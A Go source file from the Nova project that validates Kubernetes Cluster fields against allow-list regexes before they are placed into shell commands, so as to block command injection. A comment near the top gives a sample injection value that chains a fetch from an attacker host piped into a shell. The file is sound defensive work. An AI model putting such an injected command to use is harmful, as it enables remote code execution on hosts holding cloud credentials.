// Copyright The Nova Authors
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.
//
// SPDX-License-Identifier: Apache-2.0

package nova

import (
	"fmt"
	"regexp"

	clusterv1alpha1 "github.com/elotl-nova/elotl-nova/pkg/apis/cluster/v1alpha1"
	"k8s.io/apimachinery/pkg/util/validation"
)

// The JIT cloud-scaling path builds shell command strings from Cluster fields
// and runs them with `bash -c`, some of them on the host that owns the local
// Kind clusters and the cloud credentials. Those fields are chosen by whoever
// can create or update a Cluster, so a value such as `x; curl attacker | sh`
// would be remote code execution on the scheduler or that host.
//
// Every value that reaches a command is therefore checked against an
// allow-list below immediately before the JIT path builds a command, so a
// Cluster written by any means (created by an agent, edited directly, or
// written by an older Nova version) cannot reach the shell.
//
// Empty values are accepted by the allow-lists: an empty word carries no shell
// metacharacter, and some fields can legitimately be unset (for example
// KubernetesCluster when the provider's node labels could not be parsed).
// Only non-empty values are matched against the patterns.
//
// validateClusterForExec is stricter about one field: it refuses an empty
// KubernetesCluster. An empty name is not a shell hazard, but it changes what
// the command targets: `kind delete cluster --name` with an empty name deletes
// Kind's default cluster, and `kind create cluster --name --image ...` reads
// --image as the cluster name.

var (
	// execSafeNameRe matches cloud cluster and nodegroup names. It covers Kind,
	// GKE and AKS names ([a-z0-9-]) as well as AWS EKS names, which also allow
	// upper case, underscore and up to 100 characters.
	execSafeNameRe = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9_-]{0,99}$`)

	// execSafeHardwareTypeRe matches nodegroup instance and accelerator types.
	// Unlike cluster and nodegroup names they may contain '.' (AWS m5.large),
	// '-' (GCE n1-standard-4) and '_' (Azure Standard_DS2_v2). The first
	// character must be alphanumeric so the value cannot be read as a flag.
	execSafeHardwareTypeRe = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._-]{0,99}$`)

	// execSafeRegionRe matches cloud regions and zones (us-west-2, eastus2,
	// us-central1-a).
	execSafeRegionRe = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9-]{0,62}$`)

	// execSafeVersionRe matches Kubernetes versions: 1.27, 1.27.3, v1.27.3,
	// provider-suffixed versions such as 1.27.3-gke.100, and semver build
	// metadata such as 1.27.3+build.1.
	execSafeVersionRe = regexp.MustCompile(`^v?[0-9]+\.[0-9]+(\.[0-9]+)?([-+][A-Za-z0-9][A-Za-z0-9.+-]*)?$`)

	// execSafeResourceGroupRe matches Azure resource group names.
	execSafeResourceGroupRe = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._()-]{0,89}$`)

	// execSafeContextRe matches a kubectl context name, or the
	// "kubectl config get-contexts" identifier it is derived from: GKE's
	// gke_<project>_<zone>_<cluster> (a legacy project id may contain ':') and
	// EKS' <cluster>.<region>.eksctl.io.
	execSafeContextRe = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._:@-]{0,200}$`)

	// execSafeImageRepoRe and execSafeImageTagRe match a container image
	// repository and tag, e.g. ghcr.io/elotl/nova-agent-dev and 1.5.0+build.1.
	execSafeImageRepoRe = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._:/-]{0,220}$`)
	execSafeImageTagRe  = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._+-]{0,127}$`)
)

func validateExecSafe(field, value string, re *regexp.Regexp) error {
	if value == "" {
		return nil
	}
	if !re.MatchString(value) {
		return fmt.Errorf("invalid %s %q: must match %s", field, value, re.String())
	}
	return nil
}

func validateKubernetesClusterName(name string) error {
	return validateExecSafe("cluster spec.kubernetescluster", name, execSafeNameRe)
}

func validateKubernetesVersion(version string) error {
	return validateExecSafe("cluster spec.kubernetesversion", version, execSafeVersionRe)
}

func validateNodegroupName(name string) error {
	return validateExecSafe("nodegroup name", name, execSafeNameRe)
}

func validateInstanceType(instanceType string) error {
	return validateExecSafe("nodegroup instance type", instanceType, execSafeHardwareTypeRe)
}

func validateAccelType(accelType string) error {
	return validateExecSafe("nodegroup accelerator type", accelType, execSafeHardwareTypeRe)
}

func validateRegion(region string) error {
	return validateExecSafe("cluster spec.region", region, execSafeRegionRe)
}

func validateZone(zone string) error {
	return validateExecSafe("cluster spec.zone", zone, execSafeRegionRe)
}

func validateResourceGroup(resourceGroup string) error {
	return validateExecSafe("cluster spec.resourcegroup", resourceGroup, execSafeResourceGroupRe)
}

func validateContextName(contextName string) error {
	return validateExecSafe("kubectl context name", contextName, execSafeContextRe)
}

func validateContainerImage(repository, tag string) error {
	if err := validateExecSafe("agent image repository", repository, execSafeImageRepoRe); err != nil {
		return err
	}
	return validateExecSafe("agent image tag", tag, execSafeImageTagRe)
}

func validateContainerImageRef(ref *DockerImageRef) error {
	if ref == nil {
		return fmt.Errorf("agent image reference is nil")
	}
	return validateContainerImage(ref.Repository, ref.Tag)
}

// validateClusterForExec rejects a Cluster whose spec would be interpolated
// into a JIT command. Call it before building any command from a Cluster.
func validateClusterForExec(cluster *clusterv1alpha1.Cluster) error {
	if cluster == nil {
		return fmt.Errorf("cluster is nil")
	}
	if cluster.Spec.KubernetesCluster == "" {
		return fmt.Errorf("cluster spec.kubernetescluster must not be empty")
	}
	if err := validateClusterDetailsForExec(&ClusterDetails{
		KubernetesCluster: cluster.Spec.KubernetesCluster,
		KubernetesVersion: cluster.Spec.KubernetesVersion,
		Region:            cluster.Spec.Region,
		Zone:              cluster.Spec.Zone,
		ResourceGroup:     cluster.Spec.ResourceGroup,
	}); err != nil {
		return err
	}
	// The delete-policy recreate paths rebuild nodegroups from status, so every
	// name and hardware setting there reaches a cloud command. Validate them at
	// the single entry point shared by the suspend and delete policies.
	for ngName, ngConfig := range cluster.Status.NodeGroupsConfigs {
		if err := validateNodegroupName(ngName); err != nil {
			return err
		}
		if err := validateInstanceType(ngConfig.InstanceType); err != nil {
			return err
		}
		if err := validateAccelType(ngConfig.AccelType); err != nil {
			return err
		}
	}
	return nil
}

// validateClusterDetailsForExec applies the same allow-lists as
// validateClusterForExec to details that are about to become a Cluster.
func validateClusterDetailsForExec(details *ClusterDetails) error {
	if details == nil {
		return fmt.Errorf("cluster details are nil")
	}
	if err := validateKubernetesClusterName(details.KubernetesCluster); err != nil {
		return err
	}
	if err := validateKubernetesVersion(details.KubernetesVersion); err != nil {
		return err
	}
	if err := validateRegion(details.Region); err != nil {
		return err
	}
	if err := validateZone(details.Zone); err != nil {
		return err
	}
	return validateResourceGroup(details.ResourceGroup)
}

// validateClusterForCreate rejects a Cluster name that the API server would
// reject anyway, so a bad name fails before anything is persisted.
//
// The JIT allow-lists are deliberately not applied here. Region and Zone are
// copied from the topology.kubernetes.io/region and /zone node labels, and
// Kubernetes label values may contain '.' and '_': an on-prem, vSphere or
// OpenStack cluster with a zone such as dc1.rack3 cannot pass execSafeRegionRe.
// Rejecting that at registration makes the agent of a cluster that will never
// take the JIT path crash-loop, and it buys no protection either, because
// validateClusterForExec runs immediately before any JIT command is built.
func validateClusterForCreate(clusterName string, details *ClusterDetails) error {
	if errs := validation.IsDNS1123Subdomain(clusterName); len(errs) > 0 {
		return fmt.Errorf("invalid cluster name %q: %v", clusterName, errs)
	}
	if details == nil {
		return fmt.Errorf("cluster details are nil")
	}
	return nil
}
